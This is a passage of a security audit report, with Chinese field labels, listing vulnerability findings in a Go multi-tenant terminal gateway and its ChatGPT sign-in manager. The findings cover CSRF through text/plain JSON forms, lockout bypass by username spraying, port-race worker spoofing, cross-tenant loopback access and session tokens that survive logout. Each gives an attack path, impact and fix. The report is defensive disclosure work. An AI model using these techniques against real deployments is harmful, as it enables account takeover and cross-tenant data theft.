- **缺失的控制**：The handler does not check that r.Host is the listener's own 127.0.0.1:port address and does not check query.Get("state") before consuming the one-shot callback, so an unauthenticated request that reaches the port first ends the attempt
- **影响**：A local process or rebinding web page that guesses or scans the ephemeral port during the five-minute window aborts the operator's ChatGPT sign-in; no code, token or account data is disclosed, so the gain is limited to denial of the sign-in attempt
- **前置条件**：The operator must have started a ChatGPT sign-in; the attacker must find the ephemeral 127.0.0.1 port inside the 5-minute window and send its request before the real browser callback arrives.
- **影响面**：own
- **修复方向**：In the handler, answer 400 and keep waiting unless r.Host equals listener.Addr().String() and r.URL.Query().Get("state") equals the generated state, and only then call callbackOnce.Do
- **核查理由**：The handler (manager.go:132-140) checks only path and method, then callbackOnce.Do forwards whatever query arrives into the only slot; ValidateCallback at manager.go:182 then rejects the unmatched state and the deferred server.Shutdown at manager.go:146-150 ends the flow. Validating query state inside the handler before consuming the one-shot slot (and checking r.Host) is the missing control; the impact is a retryable denial only.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-6079aeccd2"></a>
#### X-6079aeccd2 ChatGPT sign-out does not take the per-account refresh lock, so an in-flight refresh restores revoked credentials and rotates away the token that was revoked

- **等级**：低（`low`） · **置信**：high · **类别**：`revocation-race` · **来源步骤**：lifecycle pass
- **位置**：`backend/ai/siwc/manager.go:464`
- **二次核查**：已确认 · 证据 backend/ai/siwc/manager.go:464-483 (Disconnect saves with no per-account lock); backend/ai/siwc/manager.go:351-354 and :383 (refresh holds the lock and saves)
- **攻击者**：The AI request path that the renderer drives (chat or context compaction on a ChatGPT-plan model), racing the operator's own Disconnect
- **到达路径**：renderer chat request -> App.ChatCompletion protocol=chatgpt -> Manager.AccountTokenWithClient takes m.refreshMu and LoadAccount (backend/ai/siwc/manager.go:351-355) -> m.refreshToken does the network exchange and the provider rotates the refresh token (backend/ai/siwc/manager.go:395) -> operator calls DisconnectChatGPTAccount (app_ai.go:3374) -> Manager.Disconnect loads the account, revokes the RefreshToken value it read (backend/ai/siwc/manager.go:468-474) and saves the cleared record (backend/ai/siwc/manager.go:481) -> the in-flight refresh then saves its updated record (backend/ai/siwc/manager.go:383) -> the account ends locally signed out but holding a fresh access token and a live refresh token that the revocation never saw
- **缺失的控制**：Disconnect does not acquire the account's entry in m.refreshMu (backend/ai/siwc/manager.go:61), so load->revoke->clear and load->refresh->save are not serialized, and the revocation acts on a record snapshot the concurrent refresh replaces
- **影响**：Sign-out is not final: the ChatGPT credentials stay in the keychain and keep working for plan inference billed to that account, and a valid refresh token survives at the provider with no local record pointing at it, so the operator's revocation cannot be repeated. The same window also bypasses the ErrAccountReconnectRequired clearing path (backend/ai/siwc/manager.go:373-379).
- **前置条件**：a token refresh is in flight (access token at or near expiry) at the instant the operator confirms sign-out
- **影响面**：own
- **修复方向**：Take the same per-account lock in Disconnect (m.refreshMu.LoadOrStore(accountID, &sync.Mutex{})) around its load, revoke and save, so revoke-and-clear cannot interleave with refresh-and-save; reload the account under the lock before revoking.
- **核查理由**：refreshMu is taken only in AccountTokenWithClient (manager.go:351-354) while Disconnect does load -> revoke -> SaveAccount without it (manager.go:464-483), so the refresh's save can re-install credentials over the cleared record; the impact is the operator's own account in a narrow race window, so low.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

### 模块：cmd/uniterm-gateway（15 条）

<a id="x-0484996c73"></a>
#### X-0484996c73 All tenant workers share the container loopback and only /api/web carries a token, so a tenant-controlled outbound request reaches another tenant's unauthentica

- **等级**：高（`high`） · **置信**：medium · **类别**：`cross-tenant-trust-boundary` · **来源步骤**：cross-unit pass
- **位置**：`cmd/uniterm-gateway/main.go:580`
- **二次核查**：已确认 · 证据 server_web_extension.go:250-260; cmd/uniterm-gateway/main.go:193, 580-584; app_database.go:1080-1086; backend/session/elasticsearch_session.go:651-670
- **成立条件（conditional）**：The Wails v3 server answers binding/runtime calls on its loopback port without the gateway's session cookie, and a tenant-reachable HTTP client can be aimed at 127.0.0.1:<port>.
- **攻击者**：P8, an authenticated tenant of the server build, which controls its own store and therefore an outbound endpoint host, port, path and body (for example the host/port of an elasticsearch, webdav or k8s endpoint it saves and connects to).
- **到达路径**：gateway authenticates the session cookie and then proxies every /wails/* and asset request to the tenant's worker (cmd/uniterm-gateway/main.go:259-289, :317) -> the worker binds the Wails HTTP server on 127.0.0.1 with the per-worker token installed only for /api/web (main.go:580-581, server_web_extension.go:255) -> worker ports are handed out sequentially from baseWorkerPort 19000 (main.go:193) -> the tenant aims its own outbound client at 127.0.0.1:<neighbour port>: EsRest (app_database.go:1080) -> ElasticsearchSession.Rest (backend/session/elasticsearch_session.go:651-690) issues the caller's method, path and body and returns up to 64 MiB of the response -> the neighbour worker answers with no credential, because the loopback binding is its only access control (inferred step: the Wails runtime/binding endpoint accepts such a request).
- **缺失的控制**：The worker's HTTP surface outside /api/web has no per-worker token, origin check or other authentication; tenant isolation is assumed from the 127.0.0.1 binding even though all tenant workers and the gateway run in one network namespace, which the comment at server_web_extension.go:252-254 itself relies on for the token.
- **影响**：One tenant can call the whole binding surface of another tenant's worker: LoadConnections, ResolveConnectionSecret, LoadIdentities, SessionWrite, SftpGet and the rest, i.e. another tenant's stored credentials, live sessions and files (A1, A4, A9).
- **前置条件**：Workers allocated sequentially from baseWorkerPort 19000 and a live elasticsearch session to 127.0.0.1:<neighbour port> (Connect only requires a 2xx GET /, which the neighbour's index.html supplies).
- **影响面**：other-tenants
- **修复方向**：Stop trusting the loopback binding: give each worker a listener only the gateway can reach (a unix domain socket in the tenant directory) or extend the per-worker token check to every route of the worker's HTTP server, with the gateway injecting the token on all proxied paths.
- **核查理由**：The gateway authenticates only the first hop and then proxies to 127.0.0.1:<port>; the worker's own listener has no per-worker authentication outside /api/web, and every tenant worker shares that loopback (same root defect as X-e43059a017, different dialer).
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-f0985f8e82"></a>
#### X-f0985f8e82 Gateway accepts any listener on the port it reserved as the tenant's worker

- **等级**：高（`high`） · **置信**：medium · **类别**：`worker-identity-spoofing` · **来源步骤**：cross-unit pass
- **位置**：`cmd/uniterm-gateway/main.go:712`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:695-721, 840-866; backend/session/tunnel_forward.go:264-273
- **成立条件（conditional）**：The deployment runs tenant workers as sibling processes in the same network namespace and user as the gateway (as deploy/docker/docker-compose.yml does with one container) and a tenant can start a listener there.
- **攻击者**：A tenant of the multi-user gateway that can start a loopback listener inside the shared worker container (optional localServices group, or any spawnable helper process).
- **到达路径**：tenant process binds 127.0.0.1:<port> in the window after allocatePortLocked closes its probe socket (cmd/uniterm-gateway/main.go:712-721) -> it answers 200 on /health, which waitForWorkerReady accepts without any worker identity (main.go:692-710) -> the gateway treats it as the victim tenant's worker and its reverse proxy/postToWorker send that tenant's traffic with X-Uniterm-Worker-Token and X-Uniterm-Worker-Admin-Token (main.go:846-866, 868-885), replacing the client-supplied admin header (main.go:862).
- **缺失的控制**：The readiness probe does not prove that the listener is the worker the gateway spawned, and the port reservation is released before the child binds, so any process that wins the race is trusted; the token is generated after the port is chosen (main.go:568-571) and only ever presented to whatever listens.
- **影响**：A tenant receives another tenant's proxied requests, its worker and admin worker tokens, and the plaintext old/new passwords posted to /api/web/credentials/rekey, i.e. full control of another tenant's worker and data (cross-tenant).
- **前置条件**：The shared-container deployment (sibling processes, same network namespace and uid), a spawn of the victim's worker (first request or after the idle reaper), and winning the race against the child's bind.
- **影响面**：other-tenants
- **修复方向**：Keep the reservation socket and pass it to the child as an inherited fd, or export a per-spawn random worker secret in the child's environment and require the health response to echo it; allocate the port only after the secret exists.
- **核查理由**：The port is reserved by opening and closing a probe socket before the child is spawned and the readiness probe accepts any 200 on /health, so nothing ties the listener to the worker the gateway started; the injected worker and admin tokens are then handed to whatever answers.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-d5c86588e8"></a>
#### X-d5c86588e8 A deleted tenant's session token authenticates as the account that is later created with the same username

- **等级**：高（`high`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1420`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1420-1424 (acceptance at main.go:1067-1073)
- **攻击者**：Tenant A, whose account an admin has deleted, holding the session token issued to it before the deletion (cookie copy, browser profile, or the same value in an Authorization header)
- **到达路径**：login issues a 24h HMAC token bound only to the username string (main.go:1186-1194, SetCookie main.go:1200) -> admin deletes the account: handleDeleteUser removes the users.json record and stops the worker (main.go:1419-1424) and sets no revocation stamp -> admin creates a new account with the same name: handleCreateUser writes PasswordChangedAt zero and no token generation (main.go:1386-1391) -> the old token is presented in the cookie or as `Authorization: Bearer` (main.go:1050-1053) -> verifyToken accepts it on signature + exp alone (main.go:1022-1046) -> the process epoch still matches because the gateway did not restart (main.go:1062) -> the name now exists and is not disabled (main.go:1067-1068) -> `claims.Iat < user.PasswordChangedAt.Unix()` is false because PasswordChangedAt is zero (main.go:1073) -> the request is proxied to the new tenant's worker (main.go:302-317)
- **缺失的控制**：Account deletion does not invalidate the tokens of the deleted account, and account creation does not stamp an identity/token generation (PasswordChangedAt is left zero), so a token issued to the previous holder of a username is re-bound to the new holder of that name
- **影响**：The removed tenant keeps full access to the tenant workspace now belonging to a different person: that tenant's connections, live terminals, file operations and AI/MCP surface, for the rest of the 24h token lifetime. With the default non-purge delete (main.go:1416) it also re-enters the previous tenant's own surviving data directory.
- **前置条件**：An admin deletes the account and later creates a new account with the same username within the token's 24 h lifetime; the gateway process has not restarted; the delete did not purge the data dir (the default).
- **影响面**：other-users
- **修复方向**：Add a random per-account token generation to UserAccount, put it in SessionClaims, compare it in authenticateRequest next to the PasswordChangedAt check, and rotate it in handleCreateUser and handleDeleteUser; at minimum set `user.PasswordChangedAt = time.Now().UTC()` when an account is created and bump it when one is deleted.
- **核查理由**：handleDeleteUser removes the users.json record and stops the worker but stamps no revocation (main.go:1420-1424), and handleCreateUser leaves PasswordChangedAt zero (main.go:1386-1391), so verifyToken + authenticateRequest accept the old signature, find the name existing and not disabled, and the only revocation comparison (`claims.Iat < user.PasswordChangedAt.Unix()`, main.go:1073) cannot fire against the zero time — a removed principal keeps access to another principal's account.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-1683dbe1e6"></a>
#### F-1683dbe1e6 No read or idle timeout on the gateway server, so an unauthenticated client can hold connections open indefinitely

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion-before-authentication` · **来源步骤**：unit review
- **位置**：`cmd/uniterm-gateway/main.go:148`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:148-151 (ReadHeaderTimeout only), :220-227 (size-only bound), :1145 and :1278 (direct body decode); deploy/docker/docker-compose.yml:6-7
- **攻击者**：An unauthenticated caller with network access to the published port (P8); they control connection count and body timing.
- **到达路径**：http.Server is built with ReadHeaderTimeout only (main.go:148-152) -> the only pre-auth body bound is MaxBytesReader for /api/auth/* (main.go:222-227), which limits size but not time -> a client trickles a body (or an authenticated-later request never sends one) and the handler's json.NewDecoder(...).Decode blocks in handleLogin (main.go:1150) or handleChangePassword (main.go:1283) while the goroutine and socket stay allocated -> the shipped deployment exposes this listener directly (deploy/docker/docker-compose.yml:6-7 publishes 8080:8080 with no proxy in front).
- **缺失的控制**：A deadline on reading the request before the caller is authenticated (ReadTimeout, IdleTimeout, or a per-request read deadline on the /api/auth/* handlers).
- **影响**：An unauthenticated attacker exhausts goroutines and file descriptors of the single gateway process and makes the login route unavailable to all tenants; the shipped compose file places no proxy in front that would add its own timeout.
- **前置条件**：None beyond network reach to the port; the shipped compose file publishes 8080:8080 with no proxy in front.
- **影响面**：other-tenants
- **修复方向**：Set srv.ReadTimeout and srv.IdleTimeout, and exempt only the streaming /api/web/* hop by giving it a separate server or a long per-request deadline via http.NewResponseController.
- **核查理由**：The server is built with ReadHeaderTimeout only — no ReadTimeout, no IdleTimeout, no per-request read deadline on /api/auth/* — and deploy/docker/docker-compose.yml publishes the listener directly, so nothing after this code adds a timeout either.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-ff7b574e43"></a>
#### X-ff7b574e43 Gateway state-changing /api/auth routes have no Origin/Referer check; the map's csrf_origin line is the SameSite=Lax attribute

- **等级**：中（`medium`） · **置信**：medium · **类别**：`missing-csrf` · **来源步骤**：entry-point pass
- **位置**：`cmd/uniterm-gateway/main.go:251`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:251 (GET logout) and main.go:1205 (SameSite=Lax); no Origin check in ServeHTTP main.go:236-300; Origin only rewritten at main.go:369 and :847
- **成立条件（conditional）**：the victim's browser reaches the gateway through an origin on the same registrable site as the gateway (a sibling subdomain the attacker can serve content from, or any origin the deployment places there), so SameSite=Lax does not stop the cross-origin request.
- **攻击者**：any principal able to serve a page to the logged-in gateway user's browser (a page on a sibling origin of the same registrable site, or any page if the cookie attribute is ever weakened); the page controls the request path and a body it submits
- **到达路径**：attacker page -> non-preflighted form POST (enctype=text/plain, body crafted as one JSON object; json.Decoder.Decode accepts the leading value and ignores the trailing '=') or top-level navigation to GET /api/auth/logout -> ServeHTTP route table with no Origin/Referer check (cmd/uniterm-gateway/main.go:251, also 276, 282, 285, 288) -> handleCreateUser main.go:1353 (body decoded at main.go:1361, account inserted into gw.users at main.go:1385), handleAdminResetPassword main.go:1443, handleDeleteUser main.go:1399 (tenant data purge at main.go:1429), handleChangePassword main.go:1278, handleLogout main.go:1225 -> clearSessionCookie main.go:1240. Inferred step: the browser attaches the SameSite=Lax session cookie (main.go:1205) to a same-site cross-origin POST and to a cross-site top-level GET navigation; this is the browser default, not a line of code.
- **缺失的控制**：an Origin (and Referer fallback) allow-list check on the state-changing /api/auth/* routes. The map reports controls.csrf_origin at cmd/uniterm-gateway/main.go:1205 for E004-04/-06/-08/-09/-10; that line is `SameSite: http.SameSiteLaxMode`, and no Origin/Referer check exists anywhere in the gateway (the only Origin handling is the reverse-proxy rewrite at main.go:369 and main.go:847, which strips the browser's Origin rather than comparing it). cmd/uniterm-gateway/cookie_test.go:68 shows SameSite=Lax is the intended CSRF control, and Lax does not restrain a same-site cross-origin request; the SPA itself only uses POST for logout (frontend/src/services/webSftpBridge.ts:355), so the GET route is an unnecessary state change.
- **影响**：Unconditionally, the GET route (main.go:251) lets any third-party page terminate the victim's session by navigation, because Lax cookies ride top-level GETs. With a sibling origin on the same registrable site (docs/wiki/another app under the same domain, or anything the deployment co-hosts), the Lax cookie rides the POST as well and an admin's browser silently creates an attacker-chosen role=admin account (main.go:1353) - which the attacker then uses normally to hold gateway admin over every tenant - or deletes a tenant (main.go:1399, optional purge of its data root at main.go:1429) or resets a tenant password (main.go:1443, which wipes that tenant's credential store through /api/web/credentials/reset).
- **前置条件**：The victim is logged in (admin for the user-management routes) and visits the attacker's page; for the POST routes the attacker's origin must be same-site with the gateway so the Lax cookie rides along.
- **影响面**：other-tenants
- **修复方向**：In ServeHTTP, before dispatching any state-changing /api/auth/* route, require the request Origin (or Referer when Origin is absent) to equal the deployment's own origin and answer 403 otherwise; also drop http.MethodGet from the /api/auth/logout route.
- **核查理由**：The only CSRF control is SameSite=Lax on the session cookie; no handler compares Origin or Referer (the gateway's only Origin handling rewrites the header when proxying to a worker), the JSON handlers ignore Content-Type, and the GET /api/auth/logout route performs a state change that the SPA does not even need.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-2cc46fe0a5"></a>
#### F-2cc46fe0a5 Per-account login lockout is wiped by username-spray, so password guessing is unbounded

- **等级**：中（`medium`） · **置信**：high · **类别**：`auth-rate-limit-bypass` · **来源步骤**：unit review
- **位置**：`cmd/uniterm-gateway/main.go:1123`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1123-1126
- **攻击者**：An unauthenticated caller who can reach the gateway listener (P8); they control the username and password of every login request, and the README states the admin username is `admin` by default.
- **到达路径**：POST /api/auth/login (cmd/uniterm-gateway/main.go:248) -> handleLogin checks logins.checkLocked (main.go:1156) -> failed attempt calls logins.countFailure (main.go:1166) -> countFailure replaces the whole attempts map once it holds more than 10000 usernames (main.go:1123-1127), which drops the victim's failure count and its lockedUntil -> checkLocked at main.go:1104 then finds no entry and the next five guesses for that account are accepted again.
- **缺失的控制**：A trim of the throttle map that preserves active lockouts; the current bound throws away every counter, including the lock that protects the account being guessed.
- **影响**：The brute-force protection the deployment documents (deploy/docker/README.md:110, '5 consecutive failures lock the account for 10 minutes') does not hold: an attacker sprays distinct usernames between guesses and gets unlimited online attempts against any account, including the admin. A guessed tenant password is also the master password of that tenant's credential store, so a hit yields every saved host of that tenant.
- **前置条件**：The gateway listener is reachable by the caller and the target account has a guessable password; the attacker has to send ~10000 failed logins with distinct usernames before each round of guesses.
- **影响面**：other-users
- **修复方向**：Never clear an entry whose lockedUntil is in the future: on overflow evict only entries with a zero lock time (or use a bounded LRU that keeps locked entries), and add a second counter keyed on the client address so one source cannot drive the spray.
- **核查理由**：`countFailure` replaces the entire `attempts` map when `len(t.attempts) > 10000` before recording the new failure, so the victim's lock and counter are erased and `checkLocked` (main.go:1104) finds no entry; the code's own comment says this bound is the spray defence, and it defeats the account lockout instead.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-dd2aab87d8"></a>
#### F-dd2aab87d8 Gateway auth routes accept any Origin, so a cross-site form can sign a victim into the attacker's account

- **等级**：中（`medium`） · **置信**：medium · **类别**：`csrf` · **来源步骤**：unit review
- **位置**：`cmd/uniterm-gateway/main.go:1145`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1150
- **攻击者**：Any account holder on the same gateway plus a web page the victim visits (P6: 'a web page on the operator's machine'); the page controls the request origin and a form body.
- **到达路径**：A cross-site form POST to /api/auth/login (routed at main.go:248) carries no gateway cookie, so SameSite=Lax does not help (it only restricts sending, not Set-Cookie) -> handleLogin reads the body with json.NewDecoder(...).Decode (main.go:1150), which accepts the first JSON value and ignores trailing bytes, so a text/plain form field name carrying the credential JSON is decoded -> the handler signs a token for the attacker's account and sets the session cookie (main.go:1189-1207) with no check of Origin or Referer anywhere in ServeHTTP (main.go:229-318); the same absence lets a cross-site top-level GET reach handleLogout (main.go:251) and clear the victim's cookie.
- **缺失的控制**：Validation of Origin/Referer (or a same-site anti-CSRF token) on the gateway's own state-changing routes, including the login route that needs no ambient credential.
- **影响**：The victim's browser is switched into a workspace the attacker controls, so connections, keys and secrets the victim enters afterwards are stored in the attacker's tenant and readable by the attacker; the logout route lets any page end a victim's session.
- **前置条件**：The attacker holds an account on the same gateway, the victim visits attacker content that auto-submits the form, and the victim then works in the switched workspace (entering credentials) for the attacker to profit.
- **影响面**：other-users
- **修复方向**：In ServeHTTP, reject any state-changing request (POST/DELETE under /api/auth/) whose Origin or Referer host is present and does not match the request host, or require a double-submit token baked into the login page; also make /api/auth/logout POST-only.
- **核查理由**：A search of cmd/uniterm-gateway finds no Origin/Referer or anti-CSRF check anywhere except the proxy's Origin rewriting, the login handler accepts any content type and decodes the first JSON value (main.go:1150), and the session cookie is set unconditionally at :1189-1207, so the state change completes with no operator-ambient credential of the victim's own.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-396a1e8b9b"></a>
#### X-396a1e8b9b Logout never revokes the session token, and the same token is also accepted as a Bearer credential

- **等级**：中（`medium`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1226`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1225-1226
- **攻击者**：Any party that has captured the session cookie or token value (a copy of the browser profile, a log or proxy that saw the plaintext 8080 hop the shipped compose file publishes, or a compromised tenant frontend reaching the same origin)
- **到达路径**：login issues a 24h token (main.go:1186-1200) -> the user signs out; handleLogout only expires the browser's copy through clearSessionCookie (main.go:1225-1226, 1266-1275) -> authenticateRequest consults no server-side session record or denylist (main.go:1048-1078): the only invalidation checks are the per-process epoch (main.go:1062) and PasswordChangedAt (main.go:1073), neither of which logout touches -> the captured value is accepted from the cookie (main.go:1050) or from `Authorization: Bearer` (main.go:1052-1053) -> proxied to the tenant worker (main.go:302-317)
- **缺失的控制**：No server-side session identity or revocation list: logout, and any other client-initiated sign-out, cannot invalidate an issued token
- **影响**：A captured session keeps full access to the tenant workspace for up to the remaining 24h token lifetime after the owner signs out, which removes the owner's only remediation short of a password change or a gateway restart.
- **前置条件**：The token is captured and the owner signs out instead of rotating the password, within 24 h of issue.
- **影响面**：other-users
- **修复方向**：Carry a per-session id (or a per-user token generation) in the claims, keep it in the user record, and bump or deny it in handleLogout before clearing the cookie; alternatively keep a small in-memory revocation set consulted in authenticateRequest.
- **核查理由**：handleLogout only expires the browser's copy through clearSessionCookie (main.go:1225-1226, 1266-1275); authenticateRequest consults no server-side session record or denylist and its only invalidation checks are the process epoch (main.go:1062) and PasswordChangedAt (main.go:1073), neither of which logout touches, so the value stays valid from the cookie or as a Bearer credential.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-e18a298a09"></a>
#### X-e18a298a09 Logout only clears the browser cookie; the session token, its worker and its per-worker token stay valid until the 24 h expiry

- **等级**：中（`medium`） · **置信**：high · **类别**：`missing-session-revocation` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1226`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1226 (clearSessionCookie only) with authenticateRequest at main.go:1048-1077
- **攻击者**：Any party holding a copy of the session cookie - on-path on the plaintext HTTP deployment the compose file documents (cmd/uniterm-gateway/main.go:1238-1256 leaves Secure off without TLS or X-Forwarded-Proto), or after any cookie disclosure
- **到达路径**：POST /api/auth/logout -> main.go:1226 clearSessionCookie sets an expired cookie and nothing else -> the same cookie still passes main.go:1058-1075 (no revocation list, no per-account stamp) -> main.go:296 returns or spawns the worker -> main.go:851-852 injects the still-current worker token -> /api/web file transfer, credential status and remote sessions keep answering
- **缺失的控制**：Server-side revocation on logout: authenticateRequest (main.go:1048-1077) checks signature, Exp, process epoch, account existence and PasswordChangedAt only
- **影响**：A victim who logs out - or who logs out to cut off a stolen session - keeps the attacker inside the tenant workspace, with the tenant's unlocked credential vault and its remote hosts, for the rest of the token lifetime
- **前置条件**：the attacker already holds the victim's session token
- **影响面**：other-users
- **修复方向**：Record a per-account SessionsValidAfter timestamp on logout and reject tokens with Iat <= it in authenticateRequest, mirroring the existing PasswordChangedAt check at main.go:1073
- **核查理由**：handleLogout only sets an expired cookie, and authenticateRequest checks signature, Exp, process epoch, account existence and PasswordChangedAt and nothing else, so the token keeps working after logout.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-c949d245b3"></a>
#### F-c949d245b3 Password change holds the global users mutex across bcrypt and a 60 s worker call, stalling every tenant's authentication

- **等级**：中（`medium`） · **置信**：high · **类别**：`denial-of-service` · **来源步骤**：unit review
- **位置**：`cmd/uniterm-gateway/main.go:1288`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1288-1307
- **攻击者**：Any authenticated tenant (P8) who knows their own current password, repeated at will.
- **到达路径**：POST /api/auth/password (main.go:276) -> handleChangePassword takes the write lock on gw.usersMu (main.go:1288, released by defer at 1289) -> bcrypt verify of currentPassword runs inside it (main.go:1291) -> postToWorker to /api/web/credentials/rekey runs inside it with a 60 s client timeout (main.go:1307, main.go:866) -> every other request blocks on gw.usersMu.RLock in authenticateRequest (main.go:1065), which Go's RWMutex denies while a writer waits, so all tenants' requests stop until the rekey returns.
- **缺失的控制**：Doing the password verification, the worker rekey and the hashing outside the lock; only the commit of the new hash needs it.
- **影响**：One tenant can keep the write lock occupied by pipelining change-password requests and starve authentication for every other tenant on the gateway; each attempt also forces a full credential-store rekey, so the cost is real even when the request fails.
- **前置条件**：A valid session cookie, knowledge of the account's own current password, and a running, unlocked worker for that user (`runningWorker` must succeed); the attacker must issue the requests back to back.
- **影响面**：other-users
- **修复方向**：Read the account under RLock, verify the current password and call the worker without holding usersMu, then take the write lock briefly to write the new hash, PasswordChangedAt and the cached password (re-checking the stored hash under the lock).
- **核查理由**：The write lock is taken at main.go:1288 before both the bcrypt verify (1291) and the rekey round trip (1307, 60 s timeout at 866) and is only released by the defer at 1289, and the same mutex is read-locked on every request at main.go:1065, so one tenant's request stalls all tenants.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-bf4250b700"></a>
#### X-bf4250b700 The change-password route verifies the account password with no attempt counter, so a stolen session can be escalated to the vault master password by unlimited

- **等级**：中（`medium`） · **置信**：high · **类别**：`unthrottled-secret-verification` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1291`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1291-1292
- **攻击者**：Holder of a valid tenant session token who does not know the account password
- **到达路径**：an authenticated request passes authenticateRequest (main.go:1048) -> POST /api/auth/password is routed to handleChangePassword (main.go:277) -> the supplied current password is checked against the stored hash (main.go:1291) and the wrong-password branch answers 401 (main.go:1292) without calling logins.checkLocked or logins.countFailure, which only handleLogin uses (main.go:1156, 1166) -> the check is reached before the running-worker requirement (main.go:1296-1307), so attempts work even while the tenant's workspace is not running; unlimited retries
- **缺失的控制**：The failure counter that protects /api/auth/login is not shared with the other route that verifies the same secret
- **影响**：Unbounded online guessing of the account password from a stolen session. In this deployment the login password is also the credential-vault master password (main.go:1172-1176, 1280-1287), so a token holder who could not unlock the vault can obtain the key to every stored credential of the tenant.
- **前置条件**：A valid (e.g. captured) session token, a password reachable within unlimited attempts, and no upstream rate limit in front of the gateway.
- **影响面**：other-users
- **修复方向**：Call logins.checkLocked before and logins.countFailure on failure (or a separate counter keyed the same way) in handleChangePassword.
- **核查理由**：handleChangePassword verifies the supplied current password against the stored hash (main.go:1291) and answers 401 without calling logins.checkLocked or logins.countFailure, the per-username 5-failures/10-minutes throttle that only handleLogin uses (main.go:1156, 1166), and the verification runs before the running-worker requirement (main.go:1296-1307), so retries are unlimited and need no workspace.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-83de02c548"></a>
#### X-83de02c548 Deleted account's session token is accepted again once an admin re-creates the same username, minting a worker and its per-worker tokens for a removed principal

- **等级**：中（`medium`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1386`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1073 (claims.Iat < user.PasswordChangedAt.Unix()) with the create handler writing no PasswordChangedAt at main.go:1386-1391
- **成立条件（conditional）**：a gateway administrator re-creates an account with the same username during the 24 h lifetime of the deleted account's session token
- **攻击者**：The removed holder of the deleted account (its still-open browser tab or a copy of its cookie), presenting the old uniterm_web_session cookie
- **到达路径**：cookie -> main.go:257 authenticateRequest -> main.go:1058 verifyToken (HMAC and Exp still valid), main.go:1062 epoch, main.go:1068 the username exists again after re-creation, main.go:1073 PasswordChangedAt is zero on the new record so the freshness check passes -> main.go:296 getOrSpawnWorker -> main.go:568 mints a fresh worker token and main.go:569 the admin token -> main.go:851-852 injects the token into the request -> server_web_extension.go:255 accepts it; the admin token reaches /credentials/rekey and /credentials/reset through main.go:864-865 and server_web_extension.go:955
- **缺失的控制**：No per-account revocation state survives deletion: handleDeleteUser (main.go:1417-1420) leaves no tombstone and no revocation stamp, and handleCreateUser writes the record at main.go:1386-1391 with PasswordChangedAt zero, which is the only token-freshness check (main.go:1073)
- **影响**：The old owner of the deleted account reaches the new account's workspace, its unlocked credential store, its remote sessions and the per-worker credential-admin surface, without knowing the new password
- **前置条件**：a gateway administrator re-creates the same username within the token lifetime
- **影响面**：other-users
- **修复方向**：Write PasswordChangedAt: time.Now().UTC() into the record created by handleCreateUser (so tokens with Iat older than the account incarnation are refused), or keep a deleted-username tombstone that authenticateRequest consults
- **核查理由**：No revocation state survives deletion and the re-created record leaves PasswordChangedAt zero, which is the only token-freshness check, so the old token is accepted against the new account.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-ad580d3cfb"></a>
#### X-ad580d3cfb Cached login password of a deleted tenant is never cleared, so a re-created account's worker unlocks the deleted tenant's credential vault

- **等级**：中（`medium`） · **置信**：high · **类别**：`retained-secret-after-delete` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1417`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1417-1420 (no delete(gw.passwords, target)) feeding main.go:575 (UNITERM_MASTER_PASSWORD) read through main.go:805-807
- **成立条件（conditional）**：the deleted account's data directory is kept (purge is not requested, which is the default) and the same username is re-created while the gateway process is running
- **攻击者**：The tenant who later receives the re-created username, doing nothing but loading the web UI
